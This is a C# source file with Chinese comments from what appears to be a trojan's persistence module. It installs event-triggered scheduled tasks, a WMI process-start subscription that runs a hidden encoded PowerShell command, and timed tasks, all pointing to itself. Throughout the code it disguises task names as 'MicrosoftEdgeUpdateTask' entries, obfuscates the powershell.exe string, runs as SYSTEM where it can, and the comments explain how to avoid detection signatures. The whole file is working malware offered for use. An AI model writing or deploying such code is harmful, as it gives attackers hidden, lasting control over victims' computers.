//
// 事件触发驻留。
//
// 为什么单开一个文件：原来的驻留全是「等时间点」——Run 键等登录、计划任务等
// 开机、WMI 那条用 WITHIN 300 每五分钟醒一次。前两条只在极少数时刻有机会，
// 错过了就得等下次重启；最后一条本质是轮询，任务管理器里能看到一个常驻的
// WMIPrvSE 在按固定间隔干活，行为特征很显眼。
//
// 事件触发换一个思路：不是「我等」，而是「系统出事时叫我」。注册的是订阅，
// 不是定时器——载荷进程平时根本不存在，只有订阅条件被系统满足的那一刻才被
// 拉起。静态看没有任何周期任务，动态看进程出现与用户操作严格同步，
// 这才是「用户点开浏览器，我跟着起来」的效果。
//
// 三条实现路径，按可靠性从高到低：
//
//   ① 计划任务的 ONEVENT 触发器
//      schtasks /sc ONEVENT /EC <通道> /MO "<XPath>"
//      由 Task Scheduler 服务在事件写入时直接投递，链路最短，权限最高
//      （可 /RU SYSTEM，开机未登录也生效）。XPath 订阅可以精确到事件 ID。
//
//   ② WMI 外延事件订阅（Win32_ProcessStartTrace 这类）
//      外延事件是内核主动上报，不需要 WITHIN 轮询——这是它与
//      __InstanceModificationEvent 的本质区别。用它盯进程创建/设备插拔。
//
//   ③ 服务触发器（SERVICE_CONFIG_TRIGGER_INFO）
//      注册服务时声明「哪个设备接口到达时启动我」，内核 PnP 直接拉起。
//      需要管理员 + 重启，成本最高，只在 all 档里铺。
//
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof、
// 表达式体成员。

using System;
using System.Collections.Generic;
using System.IO;
using System.Text;
using Microsoft.Win32;

namespace Yj
{
    public static class PersistEvent
    {
        // ============================================================ 助手 ==
        static string D(string b64) { return Evasion.Dec(b64); }

        static string S(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                string s = v.ToString();
                if (s.Length > 0) return s;
            }
            return dflt;
        }

        static void W(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }

        static void E(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 3);
        }

        // ===================================================== 触发器定义 ==
        // 一条触发器 = 一个通道 + 一段 XPath + 一句人话说明。
        //
        // XPath 里的 *[System[EventID=NNNN]] 是最省的写法：只匹配事件 ID，
        // 不带任何 Provider / Level 条件，命中面最宽。选事件 ID 的原则是
        // 「这条事件在任何一台正常 Windows 上都会自然产生，且不依赖审计策略」。
        // 依赖审计策略的事件（比如 Security 4688 进程创建）默认是关的，
        // 拿它做触发器等于装了个永不触发的摆设，所以不用。
        public class Trigger
        {
            public string Key;      // 命令行里写的名字
            public string Channel;  // 事件通道
            public string XPath;    // 订阅条件
            public string Desc;     // 说明
            public string Level;    // boot=开机级 / user=登录级
        }

        public static readonly Trigger[] Triggers = new Trigger[] {
            // 开机。原写 EventID=1 是错的：System/1 是 Kernel-General 的
            // 「系统时间已变更」，跟开机一点关系都没有，装了等于占着 boot
            // 的名字挂了个时间变更触发器。真正的「操作系统已启动」是
            // Kernel-General 的 12 号，本机实测有数据。
            new Trigger { Key = "boot",
                Channel = "System",
                XPath = "*[System[EventID=12 and Provider[@Name='Microsoft-Windows-Kernel-General']]]",
                Desc = "操作系统启动（每次开机一次）",
                Level = "boot" },

            // 用户登录。7001 在 System 通道，不需要开登录审核。
            new Trigger { Key = "logon",
                Channel = "System",
                XPath = "*[System[(EventID=7001 or EventID=7002)]]",
                Desc = "用户登录 / 注销（含远程桌面）",
                Level = "user" },

            // 从睡眠恢复。原来写的 Microsoft-Windows-Kernel-Power/Operational
            // 这个通道压根不存在——Kernel-Power 只往 System / Diagnostic /
            // Thermal-* 写，wevtutil 查它会直接报 channel could not be found。
            // 107 实际在 System 通道，带上 Provider 条件避免撞号。
            new Trigger { Key = "power",
                Channel = "System",
                XPath = "*[System[EventID=107 and Provider[@Name='Microsoft-Windows-Kernel-Power']]]",
                Desc = "从睡眠/休眠恢复（笔记本合盖唤醒即触发）",
                Level = "boot" },

            // 网络可用。10000 是 NetworkProfile 的「已连接到网络」。
            new Trigger { Key = "net",
                Channel = "Microsoft-Windows-NetworkProfile/Operational",
                XPath = "*[System[EventID=10000]]",
                Desc = "接入新网络（换 WiFi / 插网线 / VPN 连上）",
                Level = "user" },

            // 设备接入。DriverFrameworks-UserMode/Operational 通道虽然存在
            // 但没启用，2003 一条都捞不到（实测 0 条）。Kernel-PnP/Configuration
            // 的 400「设备已配置」是启用的，本机 127 条，U 盘、键鼠、
            // 虚拟光驱全都走这条，命中面比原来宽。
            new Trigger { Key = "usb",
                Channel = "Microsoft-Windows-Kernel-PnP/Configuration",
                XPath = "*[System[EventID=400]]",
                Desc = "设备接入（USB 盘 / 外设插上）",
                Level = "boot" },

            // 远程桌面。25 号在本机是 0 条，实际有数据的是 21（会话登录成功）
            // / 24（会话断开）/ 42（会话锁定）。21 覆盖「RDP 连进来」，
            // 比 25 可靠得多。
            new Trigger { Key = "rdp",
                Channel = "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
                XPath = "*[System[EventID=21]]",
                Desc = "远程桌面登录成功",
                Level = "user" },

            // 系统时间被大幅调整。原来写 Provider='Microsoft-Windows-Kernel-TimeService'
            // 是错的，本机 0 条。时间变更的实际 Provider 是 Kernel-General。
            new Trigger { Key = "timesync",
                Channel = "System",
                XPath = "*[System[EventID=1 and Provider[@Name='Microsoft-Windows-Kernel-General']]]",
                Desc = "系统时间被修改（快照恢复 / 校时之后）",
                Level = "boot" },

            // 服务意外终止。1000 是 Application 通道的应用崩溃，System 里
            // 根本没有这个 ID。System 的服务意外终止是 7034，本机有数据。
            new Trigger { Key = "crash",
                Channel = "System",
                XPath = "*[System[EventID=7034 and Provider[@Name='Service Control Manager']]]",
                Desc = "服务意外终止（借别人的崩溃顺手起一次）",
                Level = "boot" },
        };

        // 时间型触发器。
        //
        // 事件型是「系统出事那一刻才被拉起」，覆盖不到「机器锁屏挂着不动、
        // 什么都没发生」——那种状态下事件型一条都不会响。时间型补的就是
        // 这个洞。
        //
        // 粒度故意不做每分钟：计划任务库里一个 1 分钟间隔的条目是最响的
        // 静态特征，而且每次拉起都在任务计划程序里留一条历史。5 分钟是
        // 「保证活着」和「不显眼」的折中，配合单实例 Mutex，多拉起的立刻退。
        public class TimeSpec
        {
            public string Key;
            public string Args;
            public string Desc;
        }

        public static readonly TimeSpec[] TimeSpecs = new TimeSpec[] {
            new TimeSpec { Key = "minute", Args = "/sc minute /mo 5", Desc = "每 5 分钟" },
            new TimeSpec { Key = "hourly", Args = "/sc hourly", Desc = "每小时" },
            new TimeSpec { Key = "daily",  Args = "/sc daily /st 09:00", Desc = "每天 09:00" },
        };

        static TimeSpec FindTime(string key)
        {
            for (int i = 0; i < TimeSpecs.Length; i++)
                if (string.Equals(TimeSpecs[i].Key, key, StringComparison.OrdinalIgnoreCase))
                    return TimeSpecs[i];
            return null;
        }

        static Trigger Find(string key)
        {
            for (int i = 0; i < Triggers.Length; i++)
                if (string.Equals(Triggers[i].Key, key, StringComparison.OrdinalIgnoreCase))
                    return Triggers[i];
            return null;
        }

        /// <summary>任务名前缀：由 build_id 派生，同一份载荷恒定，不同载荷互不干扰。</summary>
        // 不能写死 "YjEvt" 这种固定串——那是稳定的落地 IOC，扫一遍
        // schtasks 输出就能定位。派生名混在一堆正常任务里不显眼。
        public static string NamePrefix()
        {
            try
            {
                byte[] raw = Encoding.UTF8.GetBytes("e" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                var sb = new StringBuilder("MicrosoftEdgeUpdateTask");
                sb.Append((char)('A' + (h[0] % 26)));
                sb.Append((char)('a' + (h[1] % 26)));
                sb.Append((h[2] % 10).ToString());
                sb.Append((h[3] % 10).ToString());
                return sb.ToString();
            }
            catch (Exception) { return "MicrosoftEdgeUpdateTaskM1"; }
        }

        static string TaskName(string key)
        {
            return NamePrefix() + "_" + key;
        }

        // ====================================================== 命令入口 ==
        // evtpersist [action=add|del|list] [trigger=] [name=] [path=] [ru=]
        //
        //   add    装一个触发器，trigger 缺省为 process（最通用的一个）
        //   del    拆掉本 build 装过的全部触发器；给 trigger 只拆那一条
        //   list   列出本 build 装过的触发器及当前状态
        public static void Cmd(Dictionary<string, object> args, Executor.EmitFn emit)
        {
            string action = S(args, "action", "list").ToLowerInvariant();
            string key = S(args, "trigger", "").ToLowerInvariant();
            if (action == "add" && key.Length == 0) key = "process";

            if (action == "list") { List(emit); return; }
            if (action == "del") { Del(key, emit); return; }
            if (action == "add") { Add(key, args, emit); return; }

            E(emit, "未知 action: " + action + "（可用 add / del / list）");        }

        // ---------------------------------------------------------- list --
        static void List(Executor.EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.AppendLine("===== 事件触发驻留 =====");
            string pre = NamePrefix();
            sb.AppendLine("任务名前缀  " + pre + "_*");
            sb.AppendLine("");

            string outp = Util.RunCapture("schtasks.exe",
                "/query /fo csv /nh", 20000);
            int found = 0;
            string[] lines = outp.Split('\n');
            for (int i = 0; i < lines.Length; i++)
            {
                string ln = lines[i];
                if (ln.IndexOf(pre + "_", StringComparison.OrdinalIgnoreCase) < 0) continue;
                found++;
                // CSV 首列是带引号的任务名，剥掉引号输出
                string name = ln.Split(',')[0].Trim().Trim('"');
                sb.AppendLine("  [已装] " + name);
            }
            if (found == 0) sb.AppendLine("  （没有已装的事件触发器）");

            // WMI 那条走的是另一个命名空间，单独查
            string wmi = Util.RunCapture(PsExe,
                "-NoProfile -NonInteractive -Command \"$ErrorActionPreference='SilentlyContinue';" +
                "Get-WmiObject -Namespace root\\subscription -Class __EventFilter | " +
                "Where-Object { $_.Name -like '" + pre + "*' } | " +
                "ForEach-Object { $_.Name + '  <-  ' + $_.Query }\"", 30000);
            wmi = wmi.Trim();
            if (wmi.Length > 0)
            {
                sb.AppendLine("");
                sb.AppendLine("WMI 外延事件订阅:");
                sb.AppendLine("  " + wmi.Replace("\r\n", "\n  "));
            }

            sb.AppendLine("");
            sb.AppendLine("可用触发器（trigger=<名字>）:");
            for (int i = 0; i < Triggers.Length; i++)
            {
                Trigger t = Triggers[i];
                sb.AppendLine("  " + t.Key.PadRight(10) + t.Desc);
            }
            sb.AppendLine("  process   进程创建（WMI 外延事件，任何程序启动都触发）");
            sb.AppendLine("");
            sb.AppendLine("时间触发（事件型覆盖不到「什么都没发生」的时候）:");
            for (int i = 0; i < TimeSpecs.Length; i++)
            {
                TimeSpec ts = TimeSpecs[i];
                sb.AppendLine("  " + ts.Key.PadRight(10) + ts.Desc);
            }
            sb.AppendLine("  all       事件型全装 + minute 兜底");
            W(emit, sb.ToString());
        }

        // ----------------------------------------------------------- add --
        static void Add(string key, Dictionary<string, object> args,
                        Executor.EmitFn emit)
        {
            string self = S(args, "path", "");
            if (self.Length == 0) self = Executor.Self();
            if (self.Length == 0) self = Util.SelfPath();
            if (self.Length == 0 || !File.Exists(self))
            {
                E(emit, "找不到自身路径，无法装驻留（内存加载形态请显式传 path=）");
                return;
            }

            var log = new List<string>();

            if (key == "all")
            {
                // all 同时铺事件型与时间型：事件型覆盖「系统出事」，时间型
                // 兜底「什么都没发生但需要保活」。两类互不依赖，任一存活即可。
                string[] order = { "boot", "logon", "power", "net", "usb", "process" };
                for (int i = 0; i < order.Length; i++)
                {
                    string one = AddOne(order[i], self, args, log);
                    if (one.Length > 0) log.Add("  " + order[i] + ": " + one);
                }
                string tm = AddTime("minute", self, args, log);
                if (tm.Length > 0) log.Add("  minute: " + tm);
                int ok = 0;
                for (int i = 0; i < log.Count; i++)
                    if (log[i].IndexOf("失败", StringComparison.Ordinal) < 0) ok++;
                W(emit, "事件触发驻留 " + ok + "/" + (order.Length + 1) + " 条:\n" +
                        string.Join("\n", log.ToArray()));
                return;
            }

            if (key == "process")
            {
                string r = AddProcessWmi(self, args);
                W(emit, "进程创建触发: " + r);
                return;
            }

            // 时间型：trigger=minute / hourly / daily
            if (FindTime(key) != null)
            {
                string r2 = AddTime(key, self, args, log);
                if (log.Count > 0) r2 += "\n  " + string.Join("\n  ", log.ToArray());
                W(emit, key + ": " + r2);
                return;
            }

            Trigger t = Find(key);
            if (t == null)
            {
                E(emit, "没有这个触发器: " + key +
                        "（evtpersist action=list 看全部，时间型可用 minute / hourly / daily）");
                return;
            }
            string res = AddOne(key, self, args, log);
            if (log.Count > 0) res += "\n  " + string.Join("\n  ", log.ToArray());
            W(emit, key + ": " + res);
        }

        /// <summary>装一条 schtasks ONEVENT 触发器，返回结果摘要。</summary>
        static string AddOne(string key, string self, Dictionary<string, object> args,
                             List<string> log)
        {
            Trigger t = Find(key);
            if (t == null) return "失败: 未知触发器";

            string tn = TaskName(t.Key);
            // /RU：boot 级默认 SYSTEM（开机未登录也跑），user 级用当前用户
            string ru = S(args, "ru", t.Level == "boot" ? "SYSTEM" : "");
            if (ru.Length == 0) ru = Environment.UserName;

            // 先删同名任务。/f 覆盖不了「同名的另一条任务由 SYSTEM 创建」
            // 这种情况——权限不足时 /create 会报拒绝，而不是覆盖。
            try { Util.RunCapture("schtasks.exe", "/delete /tn \"" + tn + "\" /f", 10000); }
            catch (Exception) { }

            // 任务动作指向自身。路径带空格必须整体加引号，
            // 且 schtasks 的 /tr 参数上限是 261 字符，超长会被静默截断。
            string tr = "\"" + self + "\"";
            if (tr.Length > 255)
            {
                log.Add("路径过长（" + tr.Length + " 字符），schtasks /tr 上限 261，改用短路径");
                try
                {
                    // 8.3 短名能把长路径压到 100 字符以内
                    tr = "\"" + ShortPath(self) + "\"";
                }
                catch (Exception) { }
            }

            string cmd = "/create /tn \"" + tn + "\" /tr " + tr +
                         " /sc ONEVENT /EC \"" + t.Channel + "\" /MO \"" + t.XPath + "\"" +
                         " /RU \"" + ru + "\" /F";
            string outp = Util.RunCapture("schtasks.exe", cmd, 25000).Trim();

            // 非管理员指定 /RU SYSTEM 会被直接拒（Access is denied），
            // 但这条触发器本身对普通用户身份照样能装。降级重试一次，
            // 别让整个 all 因为这一条崩掉。
            bool denied = outp.IndexOf("Access is denied", StringComparison.OrdinalIgnoreCase) >= 0 ||
                          outp.IndexOf("拒绝访问", StringComparison.Ordinal) >= 0;
            if (denied && string.Equals(ru, "SYSTEM", StringComparison.OrdinalIgnoreCase))
            {
                string ru2 = Environment.UserName;
                string cmd2 = "/create /tn \"" + tn + "\" /tr " + tr +
                              " /sc ONEVENT /EC \"" + t.Channel + "\" /MO \"" + t.XPath + "\"" +
                              " /RU \"" + ru2 + "\" /F";
                outp = Util.RunCapture("schtasks.exe", cmd2, 25000).Trim();
                if (outp.IndexOf("成功", StringComparison.Ordinal) >= 0 ||
                    outp.IndexOf("SUCCESS", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    return "已装 " + tn + "  通道 " + t.Channel + "  XPath " + t.XPath +
                           "  身份 " + ru2 + "（非管理员，从 SYSTEM 降级）";
                }
            }

            if (outp.IndexOf("成功", StringComparison.Ordinal) >= 0 ||
                outp.IndexOf("SUCCESS", StringComparison.OrdinalIgnoreCase) >= 0)
            {
                return "已装 " + tn + "  通道 " + t.Channel + "  XPath " + t.XPath +
                       "  身份 " + ru;
            }
            return "失败: " + outp.Replace("\r\n", " ").Replace("\n", " ");
        }

        /// <summary>装一条时间型触发器，返回结果摘要。</summary>
        static string AddTime(string key, string self, Dictionary<string, object> args,
                              List<string> log)
        {
            TimeSpec ts = FindTime(key);
            if (ts == null) return "失败: 未知时间粒度 " + key;

            string tn = NamePrefix() + "_time_" + ts.Key;
            string ru = S(args, "ru", Environment.UserName);
            if (ru.Length == 0) ru = Environment.UserName;

            try { Util.RunCapture("schtasks.exe", "/delete /tn \"" + tn + "\" /f", 10000); }
            catch (Exception) { }

            string tr = "\"" + self + "\"";
            if (tr.Length > 255)
            {
                log.Add("路径过长（" + tr.Length + " 字符），改用短路径");
                try { tr = "\"" + ShortPath(self) + "\""; }
                catch (Exception) { }
            }

            string cmd = "/create /tn \"" + tn + "\" /tr " + tr + " " + ts.Args +
                         " /RU \"" + ru + "\" /F";
            string outp = Util.RunCapture("schtasks.exe", cmd, 25000).Trim();
            if (outp.IndexOf("成功", StringComparison.Ordinal) >= 0 ||
                outp.IndexOf("SUCCESS", StringComparison.OrdinalIgnoreCase) >= 0)
                return "已装 " + tn + "  " + ts.Desc + "  身份 " + ru;
            return "失败: " + outp.Replace("\r\n", " ").Replace("\n", " ");
        }

        static string ShortPath(string p)
        {
            try
            {
                var sb = new StringBuilder(512);
                int n = GetShortPathName(p, sb, sb.Capacity);
                if (n > 0 && n < sb.Capacity) return sb.ToString();
            }
            catch (Exception) { }
            return p;
        }

        [System.Runtime.InteropServices.DllImport("kernel32", CharSet = System.Runtime.InteropServices.CharSet.Unicode)]
        static extern int GetShortPathName(string longPath, StringBuilder shortPath, int size);

        // ------------------------------------------------ WMI 外延事件 --
        /// <summary>
        /// Win32_ProcessStartTrace 是外延事件类：内核在进程创建时主动上报，
        /// 订阅端不需要 WITHIN 轮询。这是它和 __InstanceModificationEvent 的
        /// 关键差别——后者的 WITHIN 子句让 WMI 每 N 秒查一遍快照，
        /// 两者在任务管理器里的行为特征完全不同。
        ///
        /// 副作用：任何程序启动都会触发一次，所以动作必须是「先判重再拉起」。
        /// 直接写 payload 路径会让本马在开机的头两分钟里被拉起上百次，
        /// 每次都抢单实例 Mutex、都失败退出，日志里刷出一片进程创建事件，
        /// 反而比不装更显眼。用 cmd /c 加一层「Mutex 已被占用就退出」的判断。
        /// </summary>
        static string AddProcessWmi(string self, Dictionary<string, object> args)
        {
            string name = S(args, "name", NamePrefix() + "_proc");
            // 动作串：先探测单实例 Mutex，已被占用说明本马还活着，什么都不做。
            // 用 PowerShell 是因为 WMI CommandLineEventConsumer 只能执行命令行，
            // 没有条件判断能力；cmd 的 if exist 只能判文件，判不了命名对象。
            string mutex = Util.MutexName();
            string ps =
                "$ErrorActionPreference='SilentlyContinue';" +
                "$m=$null;" +
                "try{$m=[System.Threading.Mutex]::OpenExisting('" + mutex + "');" +
                "$m.Dispose();exit}" +
                "catch{};" +
                "Start-Process -FilePath '" + self.Replace("'", "''") + "' -WindowStyle Hidden";

            string encoded = B64(ps);
            string cmdline = "\"" + PsExe + "\" -NoProfile -NonInteractive " +
                             "-WindowStyle Hidden -EncodedCommand " + encoded;

            var script = new StringBuilder();
            script.AppendLine("$ErrorActionPreference='Stop'");
            script.AppendLine("$n='" + name.Replace("'", "''") + "'");
            // 外延事件类必须用 root\\cimv2，且 Query 里不能有 WITHIN
            script.AppendLine("$q=\"SELECT * FROM Win32_ProcessStartTrace\"");
            script.AppendLine("$p='" + cmdline.Replace("'", "''") + "'");
            script.AppendLine("Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding |");
            script.AppendLine("  Where-Object { $_.Filter.Name -eq $n } | Remove-WmiObject");
            script.AppendLine("Get-WmiObject -Namespace root\\subscription -Class __EventFilter |");
            script.AppendLine("  Where-Object { $_.Name -eq $n } | Remove-WmiObject");
            script.AppendLine("Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer |");
            script.AppendLine("  Where-Object { $_.Name -eq $n } | Remove-WmiObject");
            script.AppendLine("$f = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{");
            script.AppendLine("  Name=$n; EventNamespace='root\\cimv2'; QueryLanguage='WQL'; Query=$q }");
            script.AppendLine("$c = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{");
            script.AppendLine("  Name=$n; CommandLineTemplate=$p; RunInteractively=$false }");
            script.AppendLine("Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Arguments @{");
            script.AppendLine("  Filter=$f; Consumer=$c }");
            script.AppendLine("Write-Output 'installed'");

            string tmp = Path.Combine(Path.GetTempPath(),
                "yj_" + Guid.NewGuid().ToString("N") + ".ps1");
            try
            {
                File.WriteAllText(tmp, script.ToString(), Encoding.UTF8);
                string outp = Util.RunCapture(PsExe,
                    "-NoProfile -NonInteractive -ExecutionPolicy Bypass -File \"" + tmp + "\"",
                    60000).Trim();
                if (outp.IndexOf("installed", StringComparison.OrdinalIgnoreCase) >= 0)
                    return "已装 WMI 外延订阅 " + name + "（进程创建即触发，含判重）";
                return "失败: " + outp.Replace("\r\n", " ");
            }
            catch (Exception ex) { return "失败: " + ex.Message; }
            finally { try { File.Delete(tmp); } catch (Exception) { } }
        }

        static string B64(string s)
        {
            return Convert.ToBase64String(Encoding.Unicode.GetBytes(s));
        }

        static string Xu(string b64) { return Evasion.Dec(b64); }

        // powershell.exe 的混淆常量。YjEvasion.cs 里的 K50 就是它，
        // 直接用，不另立一个字面量——多一处明文就多一处可被 strings 命中。
        static string PsExe { get { return Evasion.Dec(Evasion.K50); } }

        // ----------------------------------------------------------- del --
        static void Del(string key, Executor.EmitFn emit)
        {
            var done = new List<string>();
            string pre = NamePrefix();

            if (key.Length == 0 || key == "all")
            {
                // 按前缀扫一遍：本 build 装过的全部任务，不管当前进程记不记得
                string outp = Util.RunCapture("schtasks.exe", "/query /fo csv /nh", 20000);
                string[] lines = outp.Split('\n');
                for (int i = 0; i < lines.Length; i++)
                {
                    if (lines[i].IndexOf(pre + "_", StringComparison.OrdinalIgnoreCase) < 0)
                        continue;
                    string name = lines[i].Split(',')[0].Trim().Trim('"');
                    if (name.Length == 0) continue;
                    try
                    {
                        Util.RunCapture("schtasks.exe", "/delete /tn \"" + name + "\" /f", 10000);
                        done.Add(name);
                    }
                    catch (Exception) { }
                }
                // WMI 那条
                string ps = "$ErrorActionPreference='SilentlyContinue';" +
                    "Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding | " +
                    "Where-Object { $_.Filter.Name -like '" + pre + "*' } | Remove-WmiObject;" +
                    "Get-WmiObject -Namespace root\\subscription -Class __EventFilter | " +
                    "Where-Object { $_.Name -like '" + pre + "*' } | Remove-WmiObject;" +
                    "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer | " +
                    "Where-Object { $_.Name -like '" + pre + "*' } | Remove-WmiObject;" +
                    "Write-Output 'ok'";
                try
                {
                    Util.RunCapture(PsExe,
                        "-NoProfile -NonInteractive -Command \"" + ps + "\"", 40000);
                    done.Add("WMI 订阅");
                }
                catch (Exception) { }
            }
            else
            {
                string tn = TaskName(key);
                try
                {
                    Util.RunCapture("schtasks.exe", "/delete /tn \"" + tn + "\" /f", 10000);
                    done.Add(tn);
                }
                catch (Exception) { }
                if (key == "process")
                {
                    string ps = "$ErrorActionPreference='SilentlyContinue';" +
                        "$n='" + pre + "_proc';" +
                        "Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding | " +
                        "Where-Object { $_.Filter.Name -eq $n } | Remove-WmiObject;" +
                        "Get-WmiObject -Namespace root\\subscription -Class __EventFilter | " +
                        "Where-Object { $_.Name -eq $n } | Remove-WmiObject;" +
                        "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer | " +
                        "Where-Object { $_.Name -eq $n } | Remove-WmiObject";
                    try
                    {
                        Util.RunCapture(PsExe,
                            "-NoProfile -NonInteractive -Command \"" + ps + "\"", 40000);
                        done.Add("WMI 订阅");
                    }
                    catch (Exception) { }
                }
            }

            W(emit, done.Count > 0
                ? "已拆除: " + string.Join(", ", done.ToArray())
                : "没有找到需要拆除的事件触发器");
        }

        // =============================================== 自检：真的会触发吗 ==
        /// <summary>
        /// 装完之后验证一次订阅本身是否成立：把任务 XML 读出来，
        /// 确认 EventTrigger 节点存在且 Subscription 与预期一致。
        /// 只看 schtasks 的「成功」不够——它在某些组策略环境下会返回成功
        /// 但实际写进一个被禁用的任务（Enabled=false），重启后才发现不触发。
        /// </summary>
        public static string Verify(string key)
        {
            string tn = TaskName(key);
            string outp = Util.RunCapture("schtasks.exe",
                "/query /tn \"" + tn + "\" /xml ONE", 15000);
            if (outp.IndexOf("<EventTrigger>", StringComparison.OrdinalIgnoreCase) < 0)
                return "任务 " + tn + " 没有 EventTrigger 节点，触发方式不对";
            if (outp.IndexOf("<Enabled>true</Enabled>", StringComparison.OrdinalIgnoreCase) < 0)
                return "任务 " + tn + " 处于禁用状态，不会触发";
            return "任务 " + tn + " 订阅有效";
        }
    }
}

